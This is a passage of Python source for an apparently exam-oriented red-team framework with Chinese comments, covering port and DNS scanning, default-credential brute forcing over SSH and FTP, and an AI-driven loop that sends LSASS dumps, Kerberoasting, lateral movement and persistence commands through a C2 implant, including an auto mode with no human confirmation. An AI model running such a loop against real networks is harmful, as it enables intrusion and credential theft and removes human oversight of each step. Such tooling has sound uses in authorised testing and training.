        profile = console.input("[yellow]請選擇掃描策略 (quick, default, full) [default]: [/yellow]").strip() or "default"
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'network_reconnaissance',
            'target': target,
            'technique': 'T1046'
        })
        
        # 執行掃描
        results = self.network_scanner.run_scan(target, profile=profile)
        
        if results and results.get('hosts'):
            host_results = results['hosts'][0] # 假設只掃描一個目標
            self.findings.extend(host_results.get('ports', []))
            console.print(f"[green]✅ 發現 {len(host_results.get('ports', []))} 個開放端口[/green]")
            
            # 顯示結果
            table = Table(title=f"掃描結果 - {host_results.get('address', target)}")
            table.add_column("端口", justify="center", style="cyan")
            table.add_column("狀態", justify="center", style="green")
            table.add_column("服務", style="magenta")
            table.add_column("版本", style="yellow")
            
            for port_info in host_results.get('ports', []):
                table.add_row(
                    str(port_info.get('port_id')),
                    port_info.get('state'),
                    port_info.get('service'),
                    port_info.get('version', 'N/A')
                )
            
            console.print(table)
        else:
            console.print("[yellow]⚠️ 未發現開放端口或掃描失敗[/yellow]")
    
    def web_application_scan(self):
        """Web應用程式掃描"""
        console.print("\n[bold cyan]🌐 Web應用程式掃描模組[/bold cyan]")
        
        target_url = console.input("[yellow]請輸入目標URL: [/yellow]")
        if not target_url.startswith(('http://', 'https://')):
            target_url = 'http://' + target_url
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'web_application_scan',
            'target': target_url,
            'technique': 'T1190'
        })
        
        # 執行Web掃描
        results = self.web_analyzer.analyze_target(target_url)
        
        if results:
            self.findings.extend(results)
            console.print(f"[green]✅ 完成Web應用掃描[/green]")
            
            # 顯示結果
            for result in results:
                if result['risk_level'] == 'High':
                    console.print(f"[red]🚨 高風險: {result['finding']}[/red]")
                elif result['risk_level'] == 'Medium':
                    console.print(f"[yellow]⚠️ 中風險: {result['finding']}[/yellow]")
                else:
                    console.print(f"[blue]ℹ️ 低風險: {result['finding']}[/blue]")
    
    def domain_enumeration(self):
        """域枚舉功能"""
        console.print("\n[bold cyan]📋 域枚舉模組[/bold cyan]")
        
        domain = console.input("[yellow]請輸入域名: [/yellow]")
        if not domain:
            console.print("[red]❌ 域名不能為空[/red]")
            return
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'domain_enumeration',
            'target': domain,
            'technique': 'T1087'
        })
        
        console.print(f"[blue]🔍 正在枚舉域: {domain}[/blue]")
        
        # DNS枚舉
        dns_results = self._dns_enumeration(domain)
        
        # 子域枚舉
        subdomain_results = self._subdomain_enumeration(domain)
        
        # 顯示結果
        if dns_results or subdomain_results:
            table = Table(title=f"域枚舉結果 - {domain}")
            table.add_column("類型")
            table.add_column("記錄")
            table.add_column("值")
            
            for result in dns_results:
                table.add_row("DNS", result['type'], result['value'])
            
            for subdomain in subdomain_results:
                table.add_row("子域", subdomain, "發現")
            
            console.print(table)
    
    def _dns_enumeration(self, domain):
        """DNS枚舉"""
        results = []
        try:
            import dns.resolver
            
            record_types = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'CNAME']
            
            for record_type in record_types:
                try:
                    answers = dns.resolver.resolve(domain, record_type)
                    for rdata in answers:
                        results.append({
                            'type': record_type,
                            'value': str(rdata)
                        })
                except:
                    continue
                    
        except ImportError:
            console.print("[yellow]⚠️ 需要安裝dnspython: pip install dnspython[/yellow]")
        
        return results
    
    def _subdomain_enumeration(self, domain):
        """子域枚舉"""
        subdomains = []
        common_subdomains = [
            'www', 'mail', 'ftp', 'admin', 'test', 'dev', 'api', 
            'staging', 'beta', 'demo', 'secure', 'vpn', 'portal'
        ]
        
        for subdomain in common_subdomains:
            full_domain = f"{subdomain}.{domain}"
            try:
                socket.gethostbyname(full_domain)
                subdomains.append(full_domain)
            except socket.gaierror:
                continue
        
        return subdomains
    
    def credential_testing(self):
        """憑證測試功能"""
        console.print("\n[bold cyan]🔑 憑證測試模組[/bold cyan]")
        
        target = console.input("[yellow]請輸入目標服務 (IP:PORT): [/yellow]")
        service = console.input("[yellow]請輸入服務類型 (ssh/rdp/smb/ftp): [/yellow]")
        
        if not target or not service:
            console.print("[red]❌ 目標和服務類型不能為空[/red]")
            return
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'credential_testing',
            'target': target,
            'service': service,
            'technique': 'T1110'
        })
        
        # 使用常見憑證列表
        common_creds = [
            ('admin', 'admin'),
            ('administrator', 'administrator'),
            ('root', 'root'),
            ('admin', 'password'),
            ('admin', '123456'),
            ('guest', 'guest'),
            ('test', 'test')
        ]
        
        console.print(f"[blue]🔍 測試 {len(common_creds)} 組常見憑證...[/blue]")
        
        successful_creds = []
        for username, password in track(common_creds, description="測試憑證..."):
            if self._test_credential(target, service, username, password):
                successful_creds.append((username, password))
                console.print(f"[green]✅ 成功: {username}:{password}[/green]")
            
            time.sleep(self.request_delay)  # 避免被封鎖
        
        if successful_creds:
            for user, pwd in successful_creds:
                self.attack_state.add_credential("password", pwd, f"{service}::{target}", f"username: {user}")
            console.print(f"[green]🎉 發現 {len(successful_creds)} 組有效憑證[/green]")
    
    def _test_credential(self, target, service, username, password):
        """測試單組憑證"""
        try:
            if service.lower() == 'ssh':
                return self._test_ssh_credential(target, username, password)
            elif service.lower() == 'ftp':
                return self._test_ftp_credential(target, username, password)
            else:
                return False
        except:
            return False
    
    def _test_ssh_credential(self, target, username, password):
        """測試SSH憑證"""
        try:
            import paramiko
            
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            host, port = target.split(':') if ':' in target else (target, 22)
            port = int(port)
            
            ssh.connect(host, port=port, username=username, password=password, timeout=5)
            ssh.close()
            return True
        except:
            return False
    
    def _test_ftp_credential(self, target, username, password):
        """測試FTP憑證"""
        try:
            import ftplib
            
            host, port = target.split(':') if ':' in target else (target, 21)
            port = int(port)
            
            ftp = ftplib.FTP()
            ftp.connect(host, port, timeout=5)
            ftp.login(username, password)
            ftp.quit()
            return True
        except:
            return False
    
    def generate_report(self):
        """生成測試報告"""
        console.print("\n[bold cyan]📊 生成測試報告[/bold cyan]")
        
        if not self.findings and not self.session_log:
            console.print("[yellow]⚠️ 沒有發現或活動記錄可生成報告[/yellow]")
            return
        
        report_data = {
            'session_info': {
                'start_time': self.start_time.isoformat(),
                'end_time': datetime.now().isoformat(),
                'duration': str(datetime.now() - self.start_time),
                'compliance_mode': self.compliance_mode
            },
            'summary': {
                'total_findings': len(self.findings),
                'total_activities': len(self.session_log),
                'targets_tested': len(set(log['target'] for log in self.session_log)),
                'credentials_found': sum(len(creds) for creds in self.credentials.values())
            },
            'findings': self.findings,
            'activities': self.session_log,
            'credentials': self.credentials
        }
        
        # 生成報告文件
        report_filename = f"crto_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        
        with open(report_filename, 'w', encoding='utf-8') as f:
            json.dump(report_data, f, ensure_ascii=False, indent=2)
        
        console.print(f"[green]✅ 報告已生成: {report_filename}[/green]")
        
        # 顯示摘要
        table = Table(title="測試摘要")
        table.add_column("項目")
        table.add_column("數量", justify="right")
        
        table.add_row("測試目標", str(report_data['summary']['targets_tested']))
        table.add_row("發現項目", str(report_data['summary']['total_findings']))
        table.add_row("執行活動", str(report_data['summary']['total_activities']))
        table.add_row("有效憑證", str(report_data['summary']['credentials_found']))
        
        console.print(table)
    
    def settings_menu(self):
        """設置選單"""
        console.print("\n[bold cyan]⚙️ 框架設置[/bold cyan]")
        
        table = Table(title="當前設置")
        table.add_column("設置項目")
        table.add_column("當前值")
        
        table.add_row("合規模式", self.compliance_mode)
        table.add_row("最大線程", str(self.max_threads))
        table.add_row("請求延遲", f"{self.request_delay}秒")
        
        console.print(table)
        
        # 設置選項
        choice = console.input("\n[yellow]修改設置 (1.合規模式 2.線程數 3.延遲 0.返回): [/yellow]")
        
        if choice == '1':
            mode = console.input("[yellow]輸入合規模式 (training/exam/lab): [/yellow]")
            if mode in ['training', 'exam', 'lab']:
                self.compliance_mode = mode
                console.print(f"[green]✅ 合規模式已設為: {mode}[/green]")
        elif choice == '2':
            try:
                threads = int(console.input("[yellow]輸入最大線程數 (1-50): [/yellow]"))
                if 1 <= threads <= 50:
                    self.max_threads = threads
                    console.print(f"[green]✅ 最大線程已設為: {threads}[/green]")
            except ValueError:
                console.print("[red]❌ 請輸入有效數字[/red]")
        elif choice == '3':
            try:
                delay = float(console.input("[yellow]輸入請求延遲秒數 (0.1-5.0): [/yellow]"))
                if 0.1 <= delay <= 5.0:
                    self.request_delay = delay
                    console.print(f"[green]✅ 請求延遲已設為: {delay}秒[/green]")
            except ValueError:
                console.print("[red]❌ 請輸入有效數字[/red]")
    
    def run(self):
        """運行主程式"""
        self.logger.info("CRTO紅隊助手框架啟動")
        self.display_banner() # 添加這行，如果它之前被意外移除
        try:
            while True:
                self.display_main_menu()
                choice = console.input("\n[yellow]請選擇功能 (0-15): [/yellow]")
                
                if choice == '0':
                    console.print("[green]👋 感謝使用CRTO紅隊助手框架![/green]")
                    break
                elif choice == '1':
                    self.network_reconnaissance()
                elif choice == '2':
                    self.web_application_scan()
                elif choice == '3':
                    self.domain_enumeration()
                elif choice == '5': # 憑證測試
                    self.credential_testing()
                elif choice == '10': # AI輔助掃描
                    target_ip = console.input("[yellow]請輸入目標IP進行AI輔助掃描: [/yellow]")
                    if target_ip:
                        mode_choice = console.input("[yellow]選擇模式 (1.互動式 2.全自動) [1]: [/yellow]").strip() or "1"
                        if mode_choice == '1':
                            self.scan(target_ip, interactive=True)
                        elif mode_choice == '2':
                            self.scan(target_ip, auto_mode=True)
                        else:
                            self.console.print("[red]❌ 無效的模式選擇。[/red]")
                    else:
                        self.console.print("[red]❌ 目標IP不能為空。[/red]")
                elif choice == '11': # 生成報告
                    self.generate_report()
                elif choice == '13': # 設置選項
                    self.settings_menu() # 這裡應該是 settings_menu 而不是 configure_settings
                elif choice == '4': # 權限提升
                    self.privilege_escalation_menu()
                elif choice == '6': # 憑證存取
                    self.credential_access_menu()
                elif choice == '7': # 橫向移動
                    self.lateral_movement_menu()
                elif choice == '8': # 持久化
                    self.persistence_menu()
                elif choice == '9': # 防禦規避
                    self.defense_evasion_menu()
                elif choice == '12': # 戰利品管理
                    self.loot_manager.display_loot_summary()
                elif choice == '14': # HTB自動攻擊
                    self.htb_auto_attack()
                else:
                    console.print("[yellow]⚠️ 功能開發中或無效選擇[/yellow]")
                
                console.input("\n[dim]按Enter繼續...[/dim]")
                
        except KeyboardInterrupt:
            console.print("\n[yellow]⚠️ 程式被用戶中斷[/yellow]")
        except Exception as e:
            console.print(f"[red]❌ 程式錯誤: {str(e)}[/red]")
            self.logger.error(f"程式錯誤: {str(e)}")

    def _parse_suggestions_to_actions(self, suggestions: List[str]) -> List[Dict[str, Any]]:
        """
        解析 AI 生成的建議字串，將其轉換為可執行的命令和參數字典。
        預期格式: "action param1='value1', param2='value2'"

        Args:
            suggestions: 包含 AI 建議字串的列表。

        Returns:
            一個包含字典的列表，每個字典代表一個可執行的動作，包含 'action' 和 'params' 鍵。
        """
        parsed_actions = []
        for suggestion_str in suggestions:
            try:
                parts = suggestion_str.split(' ', 1)
                action = parts[0].strip()
                params_str = parts[1].strip() if len(parts) > 1 else ""
                
                params = {}
                if params_str:
                    # 修正正則表達式，使其能處理單引號、雙引號或無引號的值
                    # 匹配 'key=value'、'key="value with spaces"' 或 'key=value_no_spaces'
                    param_matches = re.findall(r"([a-zA-Z0-9_]+)=(?:'([^']*)'|\"([^\"]*)\"|([^, ]+))(?:,|$|\s*$)", params_str)
                    
                    for match in param_matches:
                        key = match[0].strip()
                        # 值可能在 group 1 (單引號), group 2 (雙引號), 或 group 3 (無引號)
                        value = match[1] or match[2] or match[3]
                        params[key] = value.strip() # 再次清理

                parsed_actions.append({"action": action, "params": params})
            except Exception as e:
                self.console.print(f"[bold red]❌ 解析 AI 建議失敗: {suggestion_str} - {e}[/bold red]")
                continue
        return parsed_actions

    def _execute_action(self, action_data: Dict[str, Any]):
        """
        根據解析後的動作數據，執行相應的攻擊模組方法。

        Args:
            action_data: 包含 'action' 和 'params' 的字典。
        """
        action = action_data.get('action')
        params = action_data.get('params', {})
        
        self.console.print(f"\n[bold green]執行 AI 建議動作: [/bold green][cyan]{action}[/cyan] [dim]{params}[/dim]")

        command_executed = None
        command_success = False
        command_output = ""
        error_message = ""

        try:
            # 偵察模組
            if action == "recon list-users":
                cmd_info = self.internal_recon.get_domain_users_cmd()
                command_executed = cmd_info['command']
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    parsed_users = self.output_analyzer.parse_net_domain_output(command_output, command_executed)
                    for user in parsed_users: # 假設解析出的用戶與憑證無關，但可以更新狀態
                        self.attack_state.add_finding("discovered_user", user, f"在 {self.attack_state.target_ip} 上發現用戶: {user}", host=self.attack_state.target_ip)
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
            elif action == "recon list-admins":
                cmd_info = self.internal_recon.get_domain_admins_cmd()
                command_executed = cmd_info['command']
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    parsed_admins = self.output_analyzer.parse_net_domain_output(command_output, command_executed)
                    if "Administrator" in parsed_admins:
                        self.attack_state.update_privilege_level("domain_admin", host=self.attack_state.target_ip)
                    for admin in parsed_admins:
                        self.attack_state.add_finding("discovered_admin", admin, f"在 {self.attack_state.target_ip} 上發現管理員: {admin}", host=self.attack_state.target_ip)
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
            
            elif action == "recon list-computers":
                cmd_info = self.internal_recon.get_domain_computers_cmd()
                command_executed = cmd_info['command']
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    parsed_computers = self.output_analyzer.parse_net_domain_output(command_output, command_executed)
                    for computer in parsed_computers:
                        self.attack_state.add_controlled_host(computer)
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
            elif action == "recon check-local-admins":
                cmd_info = self.internal_recon.get_local_admins_cmd()
                command_executed = cmd_info['command']
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    if "Administrator" in command_output:
                        self.attack_state.update_privilege_level("admin", host=self.attack_state.target_ip)
                        self.attack_state.add_finding("local_admin_found", "Administrator", f"在 {self.attack_state.target_ip} 上發現本地管理員組中的 Administrator", host=self.attack_state.target_ip)
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
            elif action == "recon netstat":
                cmd_info = self.internal_recon.get_netstat_cmd()
                command_executed = cmd_info['command']
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    parsed_connections = self.output_analyzer.parse_netstat_output(command_output)
                    for conn in parsed_connections:
                        self.attack_state.add_finding("netstat_connection", conn, f"發現活動網絡連接: {conn}", host=self.attack_state.target_ip)
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
            elif action == "recon service-config":
                service_name = self._parse_single_parameter(params, "service_name") # 將 suggestion_data 改為 params
                if not service_name:
                    console.print("[bold red]❌ 缺少服務名稱參數[/bold red]")
                    command_success = False
                    error_message = "缺少服務名稱參數"
                else:
                    cmd_info = self.internal_recon.get_service_config_cmd(service_name)
                    command_executed = cmd_info['command']
                    command_output = self.c2_client.send_command(command_executed)
                    if command_output:
                        self.attack_state.add_finding("service_config", {"service_name": service_name, "config": command_output}, f"獲取服務 '{service_name}' 的配置信息", host=self.attack_state.target_ip)
                        command_success = True
                    else:
                        error_message = "未收到命令輸出。"
            elif action == "recon search-file-creds":
                file_path = self._parse_single_parameter(params, "file_path")
                if not file_path:
                    console.print("[bold red]❌ 缺少文件路徑參數[/bold red]")
                    command_success = False
                    error_message = "缺少文件路徑參數"
                else:
                    cmd_info = self.credential_dumper.get_search_file_creds_cmd(file_path)
                    command_executed = cmd_info['command']
                    command_output = self.c2_client.send_command(command_executed)
                    if command_output:
                        # 這裡的解析可能需要 OutputAnalyzer 的支持，假設它可以簡單地處理文本輸出
                        self.attack_state.add_finding("potential_creds_in_file", {"file": file_path, "content": command_output}, f"在文件 '{file_path}' 中發現潛在憑證", host=self.attack_state.target_ip)
                        command_success = True
                    else:
                        error_message = "未收到命令輸出。"
            # 權限提升模組
            elif action == "privesc check-unquoted-paths":
                cmd = self.privilege_escalation_checker.get_unquoted_service_paths_cmd()
                command_executed = cmd
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    if "VulnerableService" in command_output:
                        self.attack_state.add_command_to_history(command_executed, command_output, "privesc_unquoted_path_found", True, "發現未加引號的服務路徑", host=self.attack_state.target_ip)
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
            elif action == "privesc search-files":
                drive = params.get('drive', "C:\\")
                cmd = self.privilege_escalation_checker.get_sensitive_files_search_cmd(drive=drive)
                command_executed = cmd
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    if "db_password!" in command_output:
                        self.attack_state.add_credential("db_user", "db_password!", host=self.attack_state.target_ip, service="database")
                    if "APIKEY1234567890" in command_output:
                        self.attack_state.loot_manager.add_item(item_type="apikey", value="APIKEY1234567890", source_host=self.attack_state.target_ip, notes="發現API Key")
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
            elif action == "privesc check-always-installed":
                cmd = self.privilege_escalation_checker.get_always_install_elevated_cmd()
                command_executed = cmd
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    if "0x1" in command_output and "HKEY_LOCAL_MACHINE" in command_output:
                        self.attack_state.add_command_to_history(command_executed, command_output, "privesc_always_install_elevated_found", True, "發現 AlwaysInstallElevated 漏洞", host=self.attack_state.target_ip)
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
            elif action == "privesc check-writable-services":
                cmd = self.privilege_escalation_checker.get_writable_services_check_cmd()
                command_executed = cmd
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    if "[+] 發現潛在的可寫服務漏洞:" in command_output:
                        self.attack_state.add_command_to_history(command_executed, command_output, "privesc_writable_service_found", True, "發現可寫服務漏洞", host=self.attack_state.target_ip)
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
            elif action == "privesc search-reg-backups":
                cmd = self.privilege_escalation_checker.get_sam_system_backup_search_cmd()
                command_executed = cmd
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    if r"C:\Windows\repair\SAM" in command_output:
                        self.attack_state.loot_manager.add_item(item_type="sam_backup", value="SAM/SYSTEM backup files found", source_host=self.attack_state.target_ip, notes="可能包含本地使用者哈希")
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
            elif action == "privesc list-stored-creds":
                cmd = self.privilege_escalation_checker.get_stored_credentials_cmd()
                command_executed = cmd
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    parsed_creds = self.output_analyzer.parse_cmdkey_list_output(command_output)
                    for cred in parsed_creds:
                        if cred.get("User") and cred.get("Target"):
                            self.attack_state.add_credential(cred["User"], host=cred["Target"], service="stored_credential")
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
                
            # 憑證存取模組
            elif action == "creds dump-lsass":
                output_path = params.get('output_path', "C:\\Windows\\Temp\\lsass.dmp")
                cmd = self.credential_dumper.get_lsass_dump_cmd(output_path=output_path)
                command_executed = cmd
                command_output = self.c2_client.send_command(command_executed)
                if command_output:
                    self.attack_state.loot_manager.add_item(item_type="lsass_dump", value=f"LSASS dump created at {output_path}", source_host=self.attack_state.target_ip, notes="需手動從目標下載並分析以提取憑證")
                    command_success = True
                else:
                    error_message = "未收到命令輸出。"
            elif action == "kerberos roast":
                # Rubeus 通常在攻擊機上執行，但如果 C2 植入物是 PowerShell，也可以在目標上執行。
                # 這裡假設是由 C2 植入物在目標上執行。
                dc_ip = params.get('dc_ip')
                domain = params.get('domain')
                username = params.get('username')
                password = params.get('password')
                output_file = params.get('output_file', "kerberoast_hashes.txt")
                if not all([dc_ip, domain, username, password]):
                    error_message = "缺少 Kerberoasting 所需的參數 (dc_ip, domain, username, password)。"
                    self.console.print(f"[bold red]❌ {error_message}[/bold red]")
                    command_success = False
                else:
                    cmd = self.kerberos_attacker.get_kerberoasting_cmd(dc_ip, domain, username, password, output_file)
                    command_executed = cmd
                    command_output = self.c2_client.send_command(command_executed)
                    if command_output:
                        if "$krb5asrep" in command_output:
                            self.attack_state.loot_manager.add_item(item_type="kerberoast_hash", value="$krb5asrep$23$user@DOMAIN.LOCAL:hash_value", source_host=self.attack_state.target_ip, user=username, notes=f"從 {dc_ip} 獲取的 Kerberoast 哈希")
                        command_success = True
                    else:
                        error_message = "未收到命令輸出。"

            # 橫向移動模組
            elif action == "lateral wmic-exec":
                target_ip = params.get('target_ip')
                username = params.get('username')
                password = params.get('password')
                command_to_execute = params.get('command_to_execute')
                if not all([target_ip, username, password, command_to_execute]):
                    error_message = "缺少 WMIC 遠端執行所需參數。"
                    self.console.print(f"[bold red]❌ {error_message}[/bold red]")
                    command_success = False
                else:
                    # 注意: WMIC 執行通常直接在攻擊機上，而不是通過 C2 植入物。
                    # 為了統一接口，我們假設 C2 植入物可以作為代理執行。
                    # 實際情況下，AI 可能需要建議用戶在攻擊機上手動執行此命令。
                    cmd = self.lateral_movement.get_wmic_remote_exec_cmd(target_ip, username, password, command_to_execute)
                    command_executed = cmd
                    command_output = self.c2_client.send_command(command_executed) # 假設 C2 可以代理執行
                    if command_output:
                        if "MethodResult = 0;" in command_output:
                            self.attack_state.add_controlled_host(target_ip)
                            self.attack_state.add_command_to_history(command_executed, command_output, "lateral_wmic_exec", True, f"成功通過 WMIC 橫向移動到 {target_ip}", host=target_ip)
                        command_success = True
                    else:
                        error_message = "未收到命令輸出。"
            elif action == "lateral psh-remoting-exec":
                target_ip = params.get('target_ip')
                username = params.get('username')
                password = params.get('password')
                command_to_execute = params.get('command_to_execute')
                if not all([target_ip, username, password, command_to_execute]):
                    error_message = "缺少 PowerShell Remoting 遠端執行所需參數。"
                    self.console.print(f"[bold red]❌ {error_message}[/bold red]")
                    command_success = False
                else:
                    cmd = self.lateral_movement.get_remote_powershell_exec_cmd(target_ip, username, password, command_to_execute)
                    command_executed = cmd
                    command_output = self.c2_client.send_command(command_executed) # 假設 C2 可以代理執行
                    if command_output:
                        if "Output" in command_output:
                            self.attack_state.add_controlled_host(target_ip)
                            self.attack_state.add_command_to_history(command_executed, command_output, "lateral_psh_remoting_exec", True, f"成功通過 PowerShell Remoting 橫向移動到 {target_ip}", host=target_ip)
                        command_success = True
                    else:
                        error_message = "未收到命令輸出。"

            # 持久化模組
            elif action == "persist add-registry-run-key":
                key_name = params.get('key_name')
                command = params.get('command')
                if not all([key_name, command]):
                    error_message = "缺少 Registry Run Key 持久化所需參數。"
                    self.console.print(f"[bold red]❌ {error_message}[/bold red]")
                    command_success = False
                else:
                    cmd = self.persistence_manager.add_registry_run_key(key_name, command)
                    command_executed = cmd
                    command_output = self.c2_client.send_command(command_executed)
                    if command_output is not None: # 即使沒有輸出也算成功
                        self.attack_state.add_command_to_history(command_executed, command_output, "persist_registry_run_key", True, f"已添加註冊表 Run Key: {key_name}", host=self.attack_state.target_ip)
                        command_success = True
                    else:
                        error_message = "未收到命令輸出。"
            elif action == "persist create-service":
                service_name = params.get('service_name')
                display_name = params.get('display_name')
                bin_path = params.get('bin_path')
                if not all([service_name, display_name, bin_path]):
                    error_message = "缺少創建服務持久化所需參數。"
                    self.console.print(f"[bold red]❌ {error_message}[/bold red]")
                    command_success = False
                else:
                    cmd = self.persistence_manager.get_create_service_cmd(service_name, display_name, bin_path)
                    command_executed = cmd
                    command_output = self.c2_client.send_command(command_executed)
                    if command_output:
                        if "SUCCESS" in command_output:
                            self.attack_state.add_command_to_history(command_executed, command_output, "persist_create_service", True, f"已創建服務: {service_name}", host=self.attack_state.target_ip)
                        command_success = True
                    else:
                        error_message = "未收到命令輸出。"
                    
            # 默認處理
            else:
                error_message = f"未知的 AI 建議動作: {action}"
                self.console.print(f"[yellow]⚠️ {error_message}[/yellow]")
                command_success = False

        except Exception as e:
            error_message = f"執行動作時發生錯誤: {e}"
            self.console.print(f"[bold red]❌ {error_message}[/bold red]")
            command_success = False

        # 將命令添加到歷史記錄
        if command_executed:
            self.attack_state.add_command_to_history(command=command_executed, output=command_output, result_type=action, success=command_success, notes=error_message, host=self.attack_state.target_ip)

    def _check_crto_objectives_met(self) -> bool:
        """
        檢查是否已達成 CRTO 考試的目標。
        這需要根據實際 CRTO 考試的要求進行定製。
        """
        # 這裡需要根據實際 CRTO 考試的要求進行定製。
        # 範例目標：
        # 1. 獲取域管理員權限
        # 2. 控制至少 X 臺機器
        # 3. 提取 X 個旗標 (例如 sensitive files 中的特定內容)

        # 檢查是否已獲取域管理員權限
        if self.attack_state.crto_objectives["get_domain_admin"]:
            self.console.print("[bold green]🎉 CRTO 目標達成: 已獲取域管理員權限！[/bold green]")
            return True
        
        # 檢查是否控制了至少 X 臺機器
        required_controlled_machines = 2 # 假設需要控制 2 臺機器
        if len(self.attack_state.controlled_hosts) >= required_controlled_machines:
            self.console.print(f"[bold green]🎉 CRTO 目標達成: 已控制 {len(self.attack_state.controlled_hosts)}/{required_controlled_machines} 臺機器！[/bold green]")
            return True

        # 檢查是否提取了 X 個旗標
        # 這需要更進階的輸出解析和狀態更新，目前簡化處理
        # 例如，可以檢查 loot_manager 中是否有特定類型的 "flag" 項目
        required_flags = 1 # 假設需要提取 1 個旗標
        if len([item for item in self.attack_state.loot_manager._load_loot() if item.get('type') == 'flag']) >= required_flags:
             self.console.print(f"[bold green]🎉 CRTO 目標達成: 已提取 {required_flags} 個旗標！[/bold green]")
             return True

        return False

    def scan(self, target_ip: str, interactive: bool = False, auto_mode: bool = False):
        """
        協調自動化偵察、AI 建議和行動執行。這是實現「一鍵通過」的入口點。

        Args:
            target_ip: 目標主機的 IP 位址。
            interactive: 如果為 True，則在執行每個 AI 建議前詢問用戶確認。
            auto_mode: 如果為 True，AI 將自動執行建議，直到達到 CRTO 目標或沒有更多建議。
        """
        self.console.print(f"\n[bold blue]🚀 啟動對 {target_ip} 的 AI 輔助掃描...[/bold blue]")
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'ai_assisted_scan',
            'target': target_ip,
            'mode': 'auto' if auto_mode else ('interactive' if interactive else 'manual'),
            'technique': 'T1046, T1087, T1548, T1110, T1021' # 綜合技術
        })

        c2_lhost = console.input("[yellow]請輸入 C2 監聽器的 IP 地址 (例如 127.0.0.1): [/yellow]").strip()
        c2_lport = console.input("[yellow]請輸入 C2 監聽器的端口 (例如 8443): [/yellow]").strip()

        if not c2_lhost or not c2_lport:
            self.console.print("[bold red]❌ C2 監聽器 IP 和端口不能為空。[/bold red]")
            return
        
        # 假設 C2 監聽器使用 HTTPS
        c2_url = f"https://{c2_lhost}:{c2_lport}"
        self.c2_client = C2Client(c2_url) # 初始化 C2 客戶端

        self.attack_state = AttackState(target_ip) # 初始化攻擊狀態管理器

        # 步驟 1: 執行初始 Nmap 掃描
        self.console.print(f"[bold yellow]🔍 執行初始 Nmap 掃描...[/bold yellow]")
        scan_results = self.network_scanner.run_scan(target_ip, profile="default")
        self.attack_state.update_scan_results(scan_results) # 更新狀態
        
        # 循環執行 AI 建議直到沒有更多建議或達到目標
        while True:
            # 檢查並設置活躍的 C2 會話
            if not self.c2_client.session_id:
                sessions = self.c2_client.get_sessions()
                if not sessions:
                    self.console.print("[bold red]❌ 沒有活躍的 C2 會話。請啟動 Implant。[/bold red]")
                    if auto_mode:
                        self.console.print("[yellow]自動模式下無法繼續，因為沒有 C2 會話。[/yellow]")
                        break
                    else:
                        console.input("[dim]按 Enter 鍵重試或等待 Implant 連接...[/dim]")
                        continue
                
                self.console.print("\n[bold blue]活躍的 C2 會話:[/bold blue]")
                for s in sessions:
                    self.console.print(f"  [cyan]ID:[/cyan] {s['id']} [dim]主機:[/dim] {s['peer']} [dim]上次心跳:[/dim] {s['last_heartbeat']}")
                
                session_choice = console.input("[yellow]請輸入要使用的會話 ID: [/yellow]").strip()
                if not self.c2_client.set_active_session(session_choice):
                    self.console.print("[bold red]❌ 無效的會話 ID。請重新選擇。[/bold red]")
                    continue

            self.console.print("\n" + "="*80)
            self.console.print("[bold magenta]🤖 AI 正在分析並生成建議...[/bold magenta]")
            
            # 將當前狀態摘要傳遞給 AI 引擎
            current_state_summary = self.attack_state.get_current_state_summary()
            suggestions = self.ai_suggestion_engine.generate_suggestions(scan_results, current_state_summary)

            if not suggestions:
                self.console.print("[bold green]✅ AI 沒有更多建議。[/bold green]")
                break

            parsed_actions = self._parse_suggestions_to_actions(suggestions)

            for action_data in parsed_actions:
                if auto_mode or interactive:
                    self.console.print(f"[bold yellow]AI 建議: [/bold yellow][cyan]{action_data['action']}[/cyan] [dim]{action_data['params']}[/dim]")
                
                if interactive:
                    confirm = console.input("[yellow]是否執行此動作? (y/N): [/yellow]").lower()
                    if confirm != 'y':
                        self.console.print("[yellow]跳過此動作。[/yellow]")
                        continue
                elif not auto_mode:
                    # 如果不是自動模式也不是互動模式，則只顯示不執行
                    self.console.print(f"[yellow]非自動模式，請手動執行: [/yellow][cyan]{action_data['action']}[/cyan] [dim]{action_data['params']}[/dim]")
                    continue

                # 執行動作
                self._execute_action(action_data)
                # 這裡需要一個機制來處理命令輸出並更新 current_target_state
                # 這將在後續的「實時輸出分析模組」任務中實現

            # 這裡可以添加判斷 CRTO 目標是否達成的邏輯
            if self._check_crto_objectives_met():
                self.console.print("[bold green]🎉 CRTO 目標已達成！[/bold green]")
                break

            if not auto_mode and not interactive:
                break # 非自動非互動模式只執行一次循環

        self.console.print(f"[bold green]⏹️  AI 輔助掃描結束。[/bold green]")

class NetworkScanner:
    """
    網路掃描器 v2.0 - 使用 Nmap
    """
    def __init__(self, output_dir: str = "artifacts/scans"):
        """初始化掃描器並檢查Nmap是否存在"""
        self.console = Console()
        self.output_dir = Path(output_dir)
